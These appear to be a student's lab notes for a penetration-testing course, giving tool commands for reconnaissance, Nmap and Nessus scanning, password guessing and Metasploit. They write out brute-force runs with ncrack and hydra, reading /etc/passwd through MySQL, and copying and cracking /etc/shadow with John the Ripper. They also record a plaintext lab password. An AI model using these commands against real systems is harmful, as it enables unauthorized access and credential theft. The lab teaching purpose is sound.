
### Assignment 1.2 - Passive Recon Tools
* TheHarvester
  * $ theHavester
  * $ theHavester -d [domain]  -b [data source(google,ping,twitter,...)]
* Metagoofil/exiftool
  * install metagoofil: $ sudo apt-get install metagoofil
  * install exiftool: $ sudo apt-get install exiftool
  * create a directory for download data: $ mkdir /home/student/metagoo_out
  * download data: $ sudo metagoofil -d [domain] -t [pdf/docx] -l [limit file download] -o [directory]
  * in the directory: $ sudo exiftool [file_name]
* dnsrecon
  * $ dnsrecon -d [domain] 

### Lab 2.1 - NMAP Capture
* NMAP Capture example: $ nmap -sS (scanning options) 192.168.1.1 (target)
* Scanning options:
  * -sA (ACK scan: ICMP ping, RST for open port, no response for closed port)
  * -sF (Fin scan: no ping, no response for open port, ACK/RST response for closed port)
  * -sP (Ping scan) 
  * -sS (SYN scan: SYN/ACK response for open port, RST response for closed port)
  * -p (port range)

### Lab 2.2 - NAMP Timing and Port Options
* Scanning options:
  * -iL (scanning target from a text file: namp -iL samples.txt)
  * -sV (standard service detection: nmap -sV 192.168.x.x)
  * -p
   * scanning a single port: nmap -p 22 192.168.x.x
   * scanning a range of ports: namp -p 1-100 192.168.x.x
  * -osscan-limit
  * -Pn (don't ICMP ping)
  * -F (fast scan)

### Lab 3.1 - NMAP Script Engine
* Command that done on 2 hosts: 192.168.13.128 and 192.168.13.129
  * -sC : scan with default script
  * --script=banner : scan that show banner was set for the open port
  * --script http-sql-injection : scan for malicious sql statements
  * --script http-headers : scan shows the http header of the host
  * --script “ssh-*” : scan shows the script that starting with the ssh

### Lab 3.2 - Nessus
* On Kali
  * Search for "Nessus start" to start the service
* Open web browser and type: https://localhost:8834/
* Login into Nessus with username: student - password: 335Champ!
* Create a new Advanced Scan
  * Go to Policies - New Policies - Advanced Scan
  * Name the scan
  * On Discovery: 
   * Host Discovery: uncheck "Test the local host"
   * Port Scanning and Service Discovery: Review options
  * Click on Assessment and review options - default should be OK
  * Click on Plugins - Disable all of the "Local Security Checks" plugin families
  * Save the policy
  * Go to Scan - New Scan - click on User Defined
  * At Target, type target's IP or host
  * Click Save
  * Launch the scan

### Lab 4.1 - Password Guessing
* Using Cewl to create a custom wordlist
  * cewl -d 2 -m 5 -w adam.txt http://192.168.4.243/bios/Goldstein.html
  * -d 2 (scan to a depth of 2); -m 5 (minimum word length of 5); -w (save the words to file)
* Only use 4-5 words
  * sudo nano adam.txt
* rsmangler: select 4-5 unique word, size will range from 9-12 characters
  * sudo rsmangler -m 9 -x 12 --file adam.txt >adamlist.txt
* Use ncrack, hydra to guess the password of http://192.168.4.246
  * sudo ncrack -v 192.168.4.246 --user agoldstein -P adamlist.txt -p http CL=1
* Use ncrack, hydra to guess the password of ssh://192.168.4.246
  * sudo ncrack -v 192.168.4.246 --user adam.goldstein -P adamlist.txt -p ssh CL=1
  * sudo hydra -l joe.eastman -P joelist.txt 192.168.4.246 -t4 ssh

### Lab 5.1 Metasploit MySQL
* Metasploit start database
  * sudo service postgresql start
  * sudo msfdb init
  * msfconsole
  * msf5 > db_status
* Create workspace
  * msf5 > workspace -a 335-Week5
* Scan against target 1 Host
  * msf5 > db_nmap -Pn 192.168.13.128
  * msf5 > services
* Auxiliary scanner module for mysql login
  * msf5 > use auxiliary/scanner/mysql/mysql_login
  * > show options
  * > set RHOSTS 192.168.13.128
  * > set USERNAME root
  * > set USER_AS_PASS true
  * > set USER_FILE users.txt
  * > run
* Outside msf5, open another terminal, use mysql client login to target 1
  * $ mysql -u root -p -h 192.168.13.128
  * $ show grants;
  * Use load_file to access /etc/passwd on target 1
    * $ SELECT LOAD_FILE('/etc/passwd/');
  * make a note for 'msfadmin' account
* Auxiliary scanner module for ssh login
  * msf5 > use auxiliary/scanner/ssh/ssh_login
  * > show options
  * > set RHOSTS 192.168.13.128
  * > set USERNAME msfadmin
  * > set USER_AS_PASS true
  * > set PASS_FILE /etc/passwd
  * > run
* Use metasploit ssh session access to target 1
  * > ssh msfadmin@192.168.13.128
  * enter password 'msfadmin'

### Lab 8.1 - John the Ripper
* Use scp to copy /etc/passwd and /etc/shadow from target 1 to Kali system
* On Kali
  * umask 077
  * unshadow /etc/passwd /etc/shadow > mypasswd
  * sudo john mypasswd
  * After a few minutes, run "sudo john --show mypasswd"

### Lab 9.1 - PHP Shell

### Lab 10.1 - SQL Attack

### Lab 11.1 - Browser Exploitation Framwork

### Lab 11.2 - BeEF

